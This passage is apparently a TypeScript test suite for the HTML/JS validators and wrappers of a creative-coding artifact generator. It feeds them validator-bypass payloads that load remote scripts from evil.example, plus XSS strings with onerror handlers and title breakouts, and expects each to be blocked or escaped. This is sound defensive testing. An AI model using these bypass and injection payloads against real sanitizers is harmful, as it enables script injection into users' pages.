      'const f = function() { function g() {} /"*/.test(x); /* drop */ const z = 1; };',
      'const o = { m() { function g() {} /"*/.test(y); /* drop */ } };',
      'class A { m() { function g() {} /"*/.test(y); /* drop */ } }',
      '<!-- Math.random()\n--> import "bogus"\nlet x = 2; while (x-->0) {}',
    ];
    for (const src of cases) {
      const primary = scanJsCommentsAndStrings(src, { blankStrings: false, allowSingleLineHtmlOpenComment: true });
      const fallback = scanJsCommentsAndStringsFallback(src, { blankStrings: false, allowSingleLineHtmlOpenComment: true }).text;
      const blankPrimary = scanJsCommentsAndStrings(src, { blankStrings: true, allowSingleLineHtmlOpenComment: true });
      const blankFallback = scanJsCommentsAndStringsFallback(src, { blankStrings: true, allowSingleLineHtmlOpenComment: true }).text;
      expect({ src, dropPrimary: primary.includes('drop'), dropFallback: fallback.includes('drop') }).toEqual({ src, dropPrimary: false, dropFallback: false });
      expect({ src, bogusPrimary: blankPrimary.includes('bogus'), bogusFallback: blankFallback.includes('bogus') }).toEqual({ src, bogusPrimary: false, bogusFallback: false });
      expect(isBalancedCode(src)).toBe(true);
    }
    const whileClose = scanJsCommentsAndStringsFallback('let x = 3; while (x-->0) {}', { blankStrings: false, allowSingleLineHtmlOpenComment: true }).text;
    expect(whileClose).toBe('let x = 3; while (x-->0) {}');
    expect(isBalancedCode('const s = "unterminated')).toBe(false);
  });

  it('W4-D3: ImportSpecifiers and LibraryRulesValidator ignore HTML prose and JS string literals', () => {
    const htmlDoc = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>Glass</title></head><body><p>This study explores how painters import "light" into glass surfaces.</p><canvas></canvas><script>console.log("ok");</script></body></html>';
    expect(CodeValidator.validate(htmlDoc, 'html')).toEqual({ valid: true, errors: [], cleanedCode: htmlDoc });
    const p5 = 'function setup(){ createCanvas(400, 400); } function draw(){ background(20); const subtitle = "how we import \'light\' into motion"; const note = "inspired by culori"; text(subtitle, 10, 20); }';
    expect(CodeValidator.validate(p5, 'p5').errors).toEqual([]);
    expect(CodeValidator.validate('import "bogus-pkg"; function setup(){ createCanvas(10,10); }', 'p5').errors.some((e) => e.includes('"bogus-pkg"'))).toBe(true);
  });

  it('W4-D4 & Comorbidity #1: unified isAlreadyWrapped handles leading/trailing comments and dataviz ignores commented SVG', () => {
    const commented = '<!-- c1 -->\n<!-- c2 -->\n<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><canvas></canvas><script>console.log(1);</script></body></html><!-- end -->';
    expect(HTMLWrapper.isAlreadyWrapped(commented)).toBe(true);
    expect(HTMLWrapper.wrap(commented, { domain: 'cinema' }).match(/<!DOCTYPE html>/gi)?.length).toBe(1);
    expect(HTMLValidator.validate(commented)).toEqual({ valid: true, errors: [] });
    const p5Wrapped = '<!-- lead -->\n<!DOCTYPE html><html><head><script src="/vendor/p5/1.9.0/p5.min.js"></script></head><body><script>function setup(){ createCanvas(10,10); }</script></body></html>';
    expect(P5Validator.validate(p5Wrapped)).toEqual({ valid: true, errors: [] });
    const threeWrapped = '<!-- lead -->\n<!DOCTYPE html><html><head><title>T</title></head><body><script type="module">import * as THREE from "three"; const s = new THREE.Scene();</script></body></html>';
    expect(ThreeValidator.validate(threeWrapped).errors.some((e) => e.includes('invalid JavaScript'))).toBe(false);
    const badDataviz = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>D</title></head><body><!-- <svg></svg> --><script>const d = d3.select("body");</script></body></html>';
    expect(CodeValidator.validate(badDataviz, 'dataviz').errors.some((e) => e.includes('<svg> or <canvas>'))).toBe(true);
  });

  it('W4-D5: CinemaValidator blocks unquoted CDN/CSS URLs, ignores commented/string URLs, and counts call-expression act IDs', () => {
    const unquoted = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>C</title></head><body><script src=https://evil.example/x.js></script><script>window.__sinterStep=()=>{};</script></body></html>';
    expect(CinemaValidator.validate(unquoted).errors.some((e) => e.includes('offline/zero-CDN'))).toBe(true);
    const cssRemote = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>C</title><style>@import "https://evil.example/a.css";</style></head><body><script>window.__sinterStep=()=>{};</script></body></html>';
    expect(CinemaValidator.validate(cssRemote).errors.some((e) => e.includes('offline/zero-CDN'))).toBe(true);
    const safeDoc = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>C</title></head><body><!-- <script src="https://cdn.example/old.js"></script> --><canvas></canvas><script>const doc = \'src="https://example.com"\'; const id = (n) => "act-"+n; const s = SinterCinema.create({}); s.act(id(1),0,1,()=>{}); s.act(id(2),1,2,()=>{});</script></body></html>';
    expect(CinemaValidator.validate(safeDoc)).toEqual({ valid: true, errors: [] });
  });

  it('W4-D6, W4-D7, Comorbidity #2 & Blind Spot #1: walkMarkup head/CSP injection skips attributes/comments/strings and escapes titles', () => {
    const attrDoc = '<!DOCTYPE html><html><head><meta name="x" content="</head>"><title>T</title></head><body></body></html>';
    const injectedAttr = HTMLWrapper.injectIntoHead(attrDoc, '<script>window.__inj=1;</script>', 'end');
    expect(injectedAttr).toContain('<meta name="x" content="</head>">');
    expect(injectedAttr.indexOf('window.__inj=1;')).toBeGreaterThan(injectedAttr.indexOf('<title>T</title>'));

    const commentedKit = '<!DOCTYPE html><html><head><!-- sinter-cinema.js --></head><body><script>window.__ok=1;</script></body></html>';
    expect(HTMLWrapper.wrap(commentedKit, { domain: 'cinema' })).toContain('<script src="/vendor/sinter-kits/1.0.0/sinter-cinema.js"></script>');

    const commentedHead = '<!-- <head> -->\n<!DOCTYPE html><html><body><script>window.__ok=1;</script></body></html>';
    const wrappedCommentedHead = HTMLWrapper.wrap(commentedHead, { domain: 'html' });
    expect(wrappedCommentedHead.indexOf('Content-Security-Policy')).toBeGreaterThan(wrappedCommentedHead.indexOf('<!DOCTYPE html>'));

    const strHead = '<!DOCTYPE html><html><body><script>const s = "<head>"; window.__ok=1;</script></body></html>';
    expect(HTMLWrapper.wrap(strHead, { domain: 'html' })).toContain('const s = "<head>";');

    const titleClose = '<!DOCTYPE html><html><head><title></head></title></head><body><script>window.__ok=1;</script></body></html>';
    const wrappedLib = HTMLWrapper.wrap(titleClose, { domain: 'html', libraries: ['culori'] });
    expect(wrappedLib.indexOf('/vendor/culori/4.0.2/culori.min.js')).toBeGreaterThan(wrappedLib.indexOf('</title>'));

    const hostileTitle = '</title></head><script>window.__xss=1</script>';
    for (const out of [
      HTMLWrapper.wrap('function setup(){ createCanvas(10,10); }', { domain: 'p5', title: hostileTitle }),
      HTMLWrapper.wrap('const scene = new THREE.Scene();', { domain: 'three', title: hostileTitle }),
      KineticWrapper.wrap('<div>hi</div>', { title: hostileTitle }),
      HTMLWrapper.wrap('<svg viewBox="0 0 10 10"><rect width="10" height="10"/></svg>', { domain: 'svg', title: hostileTitle }),
    ]) {
      expect(out).not.toContain('<script>window.__xss=1</script>');
      expect(out).toContain('&lt;/title&gt;&lt;/head&gt;&lt;script&gt;');
    }
  });

  it('W4-D8: HeadlessRenderer preserves <!DOCTYPE html> first for nbe/tone and CanvasRecorder injects step mode for wrapped THREE', async () => {
    for (const dom of ['nbe', 'tone'] as const) {
      let capturedHtml = '';
      const renderer = new HeadlessRenderer();
      const fakePage = {
        on() {}, setViewportSize: async () => {}, goto: async () => {},
        setContent: async (html: string) => { capturedHtml = html; },
        waitForFunction: async () => true, waitForTimeout: async () => {},
        evaluate: async () => ({ state: 'ready', signals: 1 }),
        screenshot: async () => Buffer.alloc(64), close: async () => {}, route: async () => {},
      };
      (renderer as unknown as { browser: unknown; context: unknown }).browser = { newContext: async () => ({ newPage: async () => fakePage, close: async () => {}, route: async () => {} }), close: async () => {} };
      (renderer as unknown as { context: unknown }).context = null;
      const doc = '<!DOCTYPE html><html><head><meta charset="utf-8"></head><body><canvas></canvas></body></html>';
      await renderer.render(doc, { domain: dom, networkPolicy: 'allow', closePageAfterRender: true });
      expect(capturedHtml.startsWith('<!DOCTYPE html>')).toBe(true);
    }

    const recorder = new CanvasRecorder({ fps: 6, duration: 0.5, width: 160, height: 90 });
    const threeDoc = '<!DOCTYPE html><html><head></head><body><script>window.__sinterStep = () => true;</script></body></html>';
    const wrappedThree = (recorder as unknown as { wrapForDomain: (c: string, d: Domain) => string }).wrapForDomain(threeDoc, Domain.THREE);
    expect(wrappedThree).toContain('<head><script>window.__sinterStepMode=true;</script></head>');
  });

  it('W4-D10: sinter-cinema skips persist dimming for persist:0 acts and ignores undefined optics overrides', () => {
    const fills: string[] = [];
    const composites: string[] = [];
    let act1Draws = 0;
    const mkCanvas = () => ({
      width: 160,
      height: 90,
      style: {},
      setAttribute() {},
      getContext: (kind: string) => (kind === '2d' ? {
        canvas: { width: 160, height: 90 },
        fillStyle: '',
        globalCompositeOperation: 'source-over',
        globalAlpha: 1,
        save() {}, restore() {}, translate() {}, rotate() {}, scale() {}, setTransform() {}, clearRect() {},
        beginPath() {}, closePath() {}, moveTo() {}, lineTo() {}, arc() {}, rect() {}, clip() {},
        fill() {}, stroke() {}, strokeRect() {}, fillText() {}, setLineDash() {},
        drawImage() { composites.push(`${this.globalCompositeOperation}:${this.globalAlpha}`); },
        fillRect() { fills.push(this.fillStyle); },
        measureText: (t: string) => ({ width: t.length * 8 }),
        createLinearGradient: () => ({ addColorStop() {} }),
      } : null),
    });
    const doc = { body: { appendChild() {}, firstChild: null }, getElementById: () => null, createElement: () => mkCanvas() };
    const win: Record<string, unknown> = { document: doc, performance: { now: () => 0 }, requestAnimationFrame: () => 1, cancelAnimationFrame() {}, __sinterStepMode: true };
    const ctx = vm.createContext({ window: win, globalThis: win, document: doc, Math, Float32Array, Uint8Array, ArrayBuffer, DataView, Promise });
    vm.runInContext(readFileSync(path.resolve('vendor/sinter-kits/1.0.0/sinter-cinema.js'), 'utf8'), ctx);
    const sc = win.SinterCinema as { create: (opts: unknown) => { act: (...a: unknown[]) => void } };

    const stage = sc.create({ width: 160, height: 90, fps: 10, duration: 4, style: 'custom', optics: { persist: 0 } });
    stage.act('a1', 0, 2, { optics: { persist: 0 } }, () => { act1Draws += 1; });
    stage.act('a2', 2, 4, { optics: { persist: 0.85 } }, () => {});
    (win.__sinterStep as (t: number, f: number, fps: number) => void)(1.0, 10, 10);
    expect(act1Draws).toBe(1);
    expect(composites.some((c) => c === 'lighter:0.92')).toBe(false);

    fills.length = 0;
    const stage2 = sc.create({ width: 160, height: 90, fps: 10, duration: 2, style: 'custom', optics: { persist: 0.5 } });
    stage2.act('u', 0, 2, { optics: { persist: undefined } }, () => {});
    (win.__sinterStep as (t: number, f: number, fps: number) => void)(0.5, 5, 10);
    expect(fills.some((f) => f.includes('NaN'))).toBe(false);
    expect(fills.some((f) => f === 'rgba(0,0,0,0.5)')).toBe(true);
  });

  it('W5-D1 & Comorbidity #1: comment-flood stays linear across ImportSpecifiers/LibraryRules/blanker and only types.ts imports @babel/parser', () => {
    scanImportSpecifiers('const warm = 1;');
    LibraryRulesValidator.validate('const warm = 1;');
    blankJsCommentsAndStrings('/* w */ const warm = 1;');

    const flood = `${'/* a */'.repeat(300_000)}\nfunction boom(){ throw new Error('x'); }`;
    const t0 = performance.now();
    expect(scanImportSpecifiers(flood)).toEqual([]);
    expect(LibraryRulesValidator.validate(flood).valid).toBe(true);
    expect(blankJsCommentsAndStrings(`${'/**/'.repeat(100_000)} const x = 1;`).includes('const x = 1;')).toBe(true);
    expect(performance.now() - t0).toBeLessThan(5_000);

    const importers: string[] = [];
    const walkSrc = (dir: string): void => {
      for (const entry of readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory()) walkSrc(full);
        else if (entry.name.endsWith('.ts') && readFileSync(full, 'utf8').includes("from '@babel/parser'")) {
          importers.push(path.relative(process.cwd(), full));
        }
      }
    };
    walkSrc(path.resolve('src'));
    expect(importers).toEqual(['src/core/validators/types.ts']);
  });

  it('W5-D2 & W5-D7: ToneGenerator preserves single-line head and JS comments; trailing/leading comment wrappers agree across domains', async () => {
    const doc = '<!DOCTYPE html><html><head><meta charset="UTF-8"><title>Tone.js Patch</title></head><body><script>const k = "<!-- keep -->"; Tone.start();</script></body></html>';
    const tg = new ToneGenerator();
    const norm = (tg as unknown as { normalizeToneArtifact: (c: string) => string }).normalizeToneArtifact(doc);
    expect(norm).toContain('<title>Tone.js Patch</title><script src="/vendor/tone/14.8.49/Tone.js"></script></head>');
    expect(norm).toContain('const k = "<!-- keep -->";');

    expect(stripTrailingHtmlComments('<!DOCTYPE html><html></html><!-- a <!-- b -->')).toBe('<!DOCTYPE html><html></html>');
    expect(stripTrailingHtmlComments('<!DOCTYPE html><html></html><!-- end --!>')).toBe('<!DOCTYPE html><html></html>');
    expect(HTMLWrapper.isAlreadyWrapped('<!-- a -->\n<!DOCTYPE html><html></html><!-- end --!>')).toBe(true);

    const noBody = '<!-- c1 -->\n<!DOCTYPE html><html><head><title>T</title></head><script>Tone.start();</script></html><!-- end -->';
    expect((GenericWrapper as unknown as { isHTMLDocument: (c: string) => boolean }).isHTMLDocument(noBody)).toBe(true);
    const genWrapped = GenericWrapper.wrap(noBody, { domain: 'tone' });
    expect(genWrapped).toContain('data-tone-preview-shell');
    expect(genWrapped).toContain('Tone.start();');
    expect(P5Wrapper.wrap('<!-- c1 -->\n<!DOCTYPE html><html><head></head><body></body></html>')).toBe('<!-- c1 -->\n<!DOCTYPE html><html><head></head><body></body></html>');

    const commentedMeta = '<!DOCTYPE html><html><head><!-- <title>T</title><meta charset="utf-8"> --></head><body><p>ok</p></body></html>';
    const htmlRes = HTMLValidator.validate(commentedMeta);
    expect(htmlRes.valid).toBe(false);
    expect(htmlRes.errors.join(' ')).toContain('<title>');
    expect(htmlRes.errors.join(' ')).toContain('charset');

    const kg = new KineticGenerator();
    const kDoc = '<!DOCTYPE html><html><head><meta name="x" content="</head>"><title>K</title></head><body><script>const s = "<head></head>";</script><style>@keyframes spin { to { opacity: 1; } }</style><div style="animation: spin 1s">x</div></body></html>';
    const kNorm = (kg as unknown as { normalizeKineticHtml: (c: string) => string }).normalizeKineticHtml(kDoc);
    expect(kNorm).toContain('<meta name="x" content="</head>">');
    expect(kNorm).toContain('const s = "<head></head>";');
    expect(kNorm.indexOf('@keyframes spin')).toBeLessThan(kNorm.indexOf('<body>'));

    const leadingDoc = '<!-- note -->\n<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><main><p>Leading-comment HTML document passing size and structure checks cleanly with extra padding bytes.</p></main></body></html>';
    const extractedLeading = extractArtifactCode(leadingDoc, 'html');
    expect(extractedLeading.kind).toBe('html');
    expect(extractedLeading.code.startsWith('<!-- note -->')).toBe(true);
    const gated = gateArtifact(leadingDoc, 'html');
    expect(gated.valid).toBe(true);
    expect(gated.kind).toBe('html');

    const tmp = mkdtempSync(path.join(os.tmpdir(), 's1ntr-exp-'));
    try {
      const outJs = path.join(tmp, 'out.js');
      await new Exporter().exportJS('<!-- note -->\n<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><main><p>Leading-comment HTML document passing min size cleanly for JS export verification.</p></main><script>const ok = 1;</script></body></html>', outJs, 'html');
      expect(readFileSync(outJs, 'utf8')).toBe('const ok = 1;');
    } finally {
      rmSync(tmp, { recursive: true, force: true });
    }
  });

  it('W5-D3 & Comorbidity #5: CinemaValidator blocks tab/LF entity URLs, CSS escapes, iframe srcdoc, body background, and 2-arg act stubs', () => {
    const baseTail = '<script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>';
    for (const payload of [
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><script src="ht&#9;tps://evil.example/tab.js"></script></head><body>${baseTail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><script src="ht&#10;tps://evil.example/nl.js"></script></head><body>${baseTail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><style>@import u\\72 l("https://evil.example/esc.css");</style></head><body>${baseTail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><iframe srcdoc="<script src='https://evil.example/sd.js'></script>"></iframe>${baseTail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body background="https://evil.example/bg.png">${baseTail}`,
    ]) {
      const res = CinemaValidator.validate(payload);
      expect(res.valid).toBe(false);
      expect(res.errors.some((e) => e.includes('offline/zero-CDN'))).toBe(true);
    }

    const fakeActs = 'const s = SinterCinema.create({duration:2}); s.act("a", 0); s.act("b", 1); const broken = (';
    const fakeRes = CinemaValidator.validate(fakeActs);
    expect(fakeRes.valid).toBe(false);
    expect(fakeRes.errors.some((e) => e.includes('found 0'))).toBe(true);
  });

  it('W5-D4 & Comorbidity #3: HTMLWrapper rewrites CSP/vendor attributes by exact span without quote breakout or decoy hijack', () => {
    const injectLibs = (HTMLWrapper as unknown as { injectVendoredLibraries: (h: string, l: string[]) => string }).injectVendoredLibraries.bind(HTMLWrapper);
    const vendorScripts = (HTMLWrapper as unknown as { vendorKnownScripts: (h: string) => string }).vendorKnownScripts.bind(HTMLWrapper);
    const sqCsp = '<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy" content=\'default-src "none"; connect-src "none";\'></head><body><script>window.__ok=1;</script></body></html>';
    const widened = injectLibs(sqCsp, ['holospot']);
    expect(widened).toContain('content="default-src &quot;none&quot;; connect-src &quot;none&quot; \'self\'; worker-src &quot;none&quot; blob: \'self\';"');
    expect(widened).not.toContain("content='default-src \"none\"; connect-src \"none\" 'self'");

    const decoy = '<!DOCTYPE html><html><head><meta data-x="content=\'decoy\'" http-equiv=Content-Security-Policy content=default-src></head><body><script data-x="src=\'https://decoy.example/a.js\'" src=https://cdn.jsdelivr.net/npm/p5@1.9.4/lib/p5.min.js></script></body></html>';
    const outDecoy = vendorScripts(injectLibs(decoy, ['culori']));
    expect(outDecoy).toContain('data-x="content=\'decoy\'"');
    expect(outDecoy).toContain('data-x="src=\'https://decoy.example/a.js\'"');
    expect(outDecoy).toContain('src="/vendor/p5/1.9.0/p5.min.js"');

    const prevOptIn = process.env.SINTER_TELEMETRY_OPT_IN;
    const prevKey = process.env.LIMINAL_POSTHOG_KEY;
    const prevHost = process.env.LIMINAL_POSTHOG_HOST;
    process.env.SINTER_TELEMETRY_OPT_IN = '1';
    process.env.LIMINAL_POSTHOG_KEY = 'phc_test';
    process.env.LIMINAL_POSTHOG_HOST = 'https://ph.example.com';
    try {
      const noSemi = '<!DOCTYPE html><html><head><meta http-equiv="Content-Security-Policy" content="script-src \'self\'; connect-src \'none\'"></head><body></body></html>';
      const phOut = (HTMLWrapper as unknown as { injectPostHog: (h: string) => string }).injectPostHog(noSemi);
      expect(phOut).toMatch(/script-src 'self' https:\/\/ph\.example\.com 'sha256-[^']+';/);
      expect(phOut).toContain('connect-src https://ph.example.com');
    } finally {
      if (prevOptIn === undefined) delete process.env.SINTER_TELEMETRY_OPT_IN; else process.env.SINTER_TELEMETRY_OPT_IN = prevOptIn;
      if (prevKey === undefined) delete process.env.LIMINAL_POSTHOG_KEY; else process.env.LIMINAL_POSTHOG_KEY = prevKey;
      if (prevHost === undefined) delete process.env.LIMINAL_POSTHOG_HOST; else process.env.LIMINAL_POSTHOG_HOST = prevHost;
    }
  });

  it('W5-D5 & W5-D6: fallback JS scanner matches Babel on 5 construct classes; LibraryRulesValidator ignores JS string literals', () => {
    const cases = [
      'const f = function(a, b) {} / 2; /* drop */ const z = 1;',
      'const f = function(a = {}) {} / 2; /* drop */ const z = 1;',
      'const b = of / 2; /* drop */ const z = 1;',
      'const a = 1\nfunction f() {} /"*/.test(x); /* drop */ const z = 1;',
      'class C {\n x = 1\n static { function g() {} /"*/.test(x); /* drop */ }\n}',
      'function f<T>(x: T): T { return x; } /"*/.test(y); /* drop */ const z = 1;',
      'interface I { a: number; } /"*/.test(y); /* drop */ const z = 1;',
      'const v = <div>hi</div>; /"*/.test(x); /* drop */ const z = 1;',
      'const w = <><span>x</span></>; /"*/.test(x); /* drop */ const z = 1;',
    ];
    for (const c of cases) {
      const fb = scanJsCommentsAndStringsFallback(c, { blankStrings: false });
      expect(fb.terminated).toBe(true);
      expect(fb.text.includes('/* drop */')).toBe(false);
    }

    expect(LibraryRulesValidator.validate('const doc = `import { bogus } from "holospot"`;').valid).toBe(true);
    expect(LibraryRulesValidator.validate('import "culori"; const hint = "never call interpolate(a, b, \'rgb\')";').valid).toBe(true);
    expect(LibraryRulesValidator.validate('import { Holo, shotCamera } from "holospot"; const h = new Holo(); const o = h.apply(m, { sizeMm: 10 }); await o.ready; shotCamera(cam, o); const note = "holo.apply(m, { size: 10 })"; const n2 = "renderer.render(scene, camera)";').valid).toBe(true);

    expect(LibraryRulesValidator.validate('import { bogus } from "holospot";').valid).toBe(false);
    expect(LibraryRulesValidator.validate('import { interpolate } from "culori"; interpolate(["#000","#fff"], "rgb");').valid).toBe(false);
    expect(LibraryRulesValidator.validate('import { Holo, shotCamera } from "holospot"; const h = new Holo(); const o = h.apply(m, { size: 10 }); await o.ready; shotCamera(cam, o);').valid).toBe(false);
  });

  it('W6-D1 & Comorbidity #1: odd-dash comments and HTML5 bogus comments cannot bypass HTMLValidator or CinemaValidator', () => {
    const cinemaTail = '<script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script>';
    const oddDashPayloads = [
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><!-- harmless ---><script src="https://evil.example/odddash.js"></script><!-- -->${cinemaTail}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><!-- harmless -----><script src="https://evil.example/odddash5.js"></script><!-- -->${cinemaTail}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><!-- harmless ---!><script src="https://evil.example/odddashbang.js"></script><!-- -->${cinemaTail}</body></html>`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><script>\n// <!-- <script> --->\n// </script><img src="https://evil.example/scriptescape2.png" onerror="window.__xss=3"><script>\n// -->\nconst s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>`,
    ];
    for (const payload of oddDashPayloads) {
      const c = CinemaValidator.validate(payload);
      expect(c.valid).toBe(false);
      expect(c.errors.some((e) => e.includes('offline/zero-CDN'))).toBe(true);
    }

    const oddDashXss = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><!-- harmless ---><img src="data:image/gif;base64,invalid" onerror="window.__xss=1"><!-- --></body></html>';
    const xssRes = HTMLValidator.validate(oddDashXss);
    expect(xssRes.valid).toBe(false);

    const oddLeadDoc = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><p>ok</p></body></html>';
    expect(HTMLValidator.validate(`<!-- lead --->\n${oddLeadDoc}`).valid).toBe(true);

    const bogusWalk = walkMarkup('<!bogus <script> ><?xml <script> ?></ <script> ><p>real</p>');
    expect(bogusWalk.tags.map((t) => t.name)).toEqual(['p']);
    expect(bogusWalk.scripts).toEqual([]);
  });

  it('W6-D2 & Comorbidity #4: CinemaValidator blocks SVG style entities/CDATA, image-set(), no-space @import, meta refresh/link, imagesrcset, archive, cite', () => {
    const tail = '<script>const s = SinterCinema.create({duration:2}); s.act("a",0,1,()=>{}); s.act("b",1,2,()=>{});</script></body></html>';
    const blocked = [
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><svg><style>body{background:url(&#104;ttps://evil.example/svgent.png)}</style></svg>${tail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><svg><style><![CDATA[body{background:url(https://evil.example/svgcdata.png)}]]></style></svg>${tail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><style>body{background-image:image-set("https://evil.example/imgset.png" 1x);}</style></head><body>${tail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><style>@import"https://evil.example/nospace.css";</style></head><body>${tail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><meta http-equiv="refresh" content="0;url=https://evil.example/refresh"></head><body>${tail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><meta http-equiv="Link" content="<https://evil.example/l.css>; rel=stylesheet"></head><body>${tail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title><link rel="preload" as="image" imagesrcset="https://evil.example/preload.png 1x"></head><body>${tail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><object archive="https://evil.example/a.jar"></object>${tail}`,
      `<!DOCTYPE html><html><head><meta charset="utf-8"><title>T</title></head><body><blockquote cite="https://evil.example/q"></blockquote>${tail}`,
    ];
    for (const payload of blocked) {
      const res = CinemaValidator.validate(payload);
      expect(res.valid).toBe(false);
      expect(res.errors.some((e) => e.includes('offline/zero-CDN'))).toBe(true);
    }
  });

  it('W6-D3, W6-D4 & Comorbidity #2: vendorKnownScripts preserves attribute whitespace and strips duplicate integrity; widenCspForLibraries is case/tab insensitive', async () => {
    const vendorScripts = (HTMLWrapper as unknown as { vendorKnownScripts: (h: string) => string }).vendorKnownScripts.bind(HTMLWrapper);
    const noSpace = '<script integrity="sha384-abc"src="https://cdn.jsdelivr.net/npm/p5@1.9.4/lib/p5.min.js" integrity="sha384-def"></script>';
    const rewritten = vendorScripts(noSpace);
    expect(rewritten).toBe('<script src="/vendor/p5/1.9.0/p5.min.js"></script>');
    expect(rewritten).not.toContain('<scriptsrc=');
    expect(rewritten).not.toContain('integrity=');

    const { widenCspForLibraries } = await import('../../../src/core/wrappers/VendoredLibraries.js');
    const upper = widenCspForLibraries("default-src 'none'; CONNECT-SRC 'none';", ['holospot']);
    expect(upper).toBe("default-src 'none'; connect-src 'self'; worker-src blob: 'self';");
    const tabbed = widenCspForLibraries("default-src 'none'; connect-src\t'none';", ['holospot']);
    expect(tabbed).toBe("default-src 'none'; connect-src 'self'; worker-src blob: 'self';");
  });

  it('W6-D5 & W7-D8: scanJsCommentsAndStringsFallback matches Babel across 350+ JS/TS/JSX constructs (blankStrings true/false)', async () => {
    const { parse: babelParse } = await import('@babel/parser');
    const babelMask = (src: string, blankStrings: boolean): string => {
      const ast = babelParse(src, {
        sourceType: 'script',
        allowReturnOutsideFunction: true,
        allowAwaitOutsideFunction: true,
        allowImportExportEverywhere: true,
        allowSuperOutsideMethod: true,
        allowNewTargetOutsideFunction: true,
        tokens: true,
        attachComment: false,
        plugins: src.includes('<div') || src.includes('<>') || src.includes('<span') || src.includes('<br')
          ? ['jsx', 'typescript', 'decorators-legacy']
          : ['typescript', 'decorators-legacy'],
      });
      const spans: Array<[number, number]> = [];
      for (const c of ast.comments ?? []) {
        if (typeof c.start === 'number' && typeof c.end === 'number' && c.end > c.start) spans.push([c.start, c.end]);
      }
      if (blankStrings) {
        const tokens = (ast as unknown as { tokens?: Array<{ type?: { label?: string }; start?: number; end?: number }> }).tokens ?? [];
        for (const t of tokens) {
          const label = t.type?.label;
          if (!label || typeof t.start !== 'number' || typeof t.end !== 'number' || t.end <= t.start) continue;
          if (label === 'string' || label === '`' || label === 'template' || label === 'jsxText' || label === 'regexp') {
            spans.push([t.start, t.end]);
          }
        }
      }
      spans.sort((a, b) => a[0] - b[0] || a[1] - b[1]);
      const chars = src.split('');
      for (const [s, e] of spans) {
        for (let k = s; k < e && k < chars.length; k += 1) {
          if (chars[k] !== '\n' && chars[k] !== '\r') chars[k] = ' ';
        }
      }
      return chars.join('');
    };

    const corpus: string[] = [
      // All 16 Wave 6 mismatches
      'const f =\nfunction () { return 1; } / a / b;',
      'const f = (\nfunction () { return 1; } / a / b\n);',
      'const x = 1 +\nfunction () { return 1; } / a / b;',
      'foo(1,\nfunction () { return 1; } / a / b);',
      'const x = cond ?\nfunction () { return 1; } / a / b : 0;',
      'const x = cond ? 1 :\nfunction () { return 1; } / a / b;',
      'const x = a ||\nfunction () { return 1; } / a / b;',
      'const C =\nclass {} / a / b;',
      'if (of / 2 / 3) {}',
      'while (of / 2 / 3) {}',
      'for (let i = 0; i < of / 2 / 3; i++) {}',
      'const C = class extends foo.bar {} / a / b;',
      'const C = class extends foo.bar() {} / a / b;',
      'const enum E { A = 1 } /abc/g;',
      'function id<T extends Record<string, number>>(x: T): T { return x; } /abc/g;',
      'const x = a! / 2 / 3;',
      // Additional JS/TS/JSX differential corpus
      'const a = 1 / 2 / 3;',
      'const r = /a\\/b[c/d]e/gi;',
      'for (const x of /ab/g.exec("ab") ?? []) {}',
      'for await (const x of /ab/g.exec("ab") ?? []) {}',
      'const f = function named(a, b = { k: 1 }) {} / 2;',
      'const g = async function (a, b) {} / 2;',
      'const C2 = class Named extends a.b.c(1, 2) { m() {} } / 2;',
      'const C3 = class extends Mixin(Base) {} / 2;',
      'const C4 = class extends a.b<string> {} / 2;',
      'export const enum E2 { X = 0 } /abc/i;',
      'function map<K extends string, V extends Map<string, number>>(m: V): K { return "" as K; } /xyz/g;',
      'const y = obj.prop! / 2 / 3;',
      'const z = arr[0]! / 2 / 3;',
      'const w = fn()! / 2 / 3;',
      'const b1 = !flag && /re/.test(s);',
      'const b2 = a != /re/.source;',
      'const s1 = "a\\"b // not comment"; /* real */ const n = 1;',
      "const s2 = 'a\\'b /* not */'; // real\nconst n = 2;",
      'const t1 = `hello ${`nested ${a / b}`} world`; /* c */',
      'const t2 = `line1\nline2 ${obj.val! / 2 / 3}`;',
      'const m1 = a++ / b; // c\nconst m2 = a-- / b; /* c2 */',
      'const m3 = (a + b) / c; /* c */',
      'const m4 = arr[1] / c; /* c */',
      'const m5 = { k: 1 } / 2; /* c */',
      'if (x) /"*/.test(y); /* c */ const z1 = 1;',
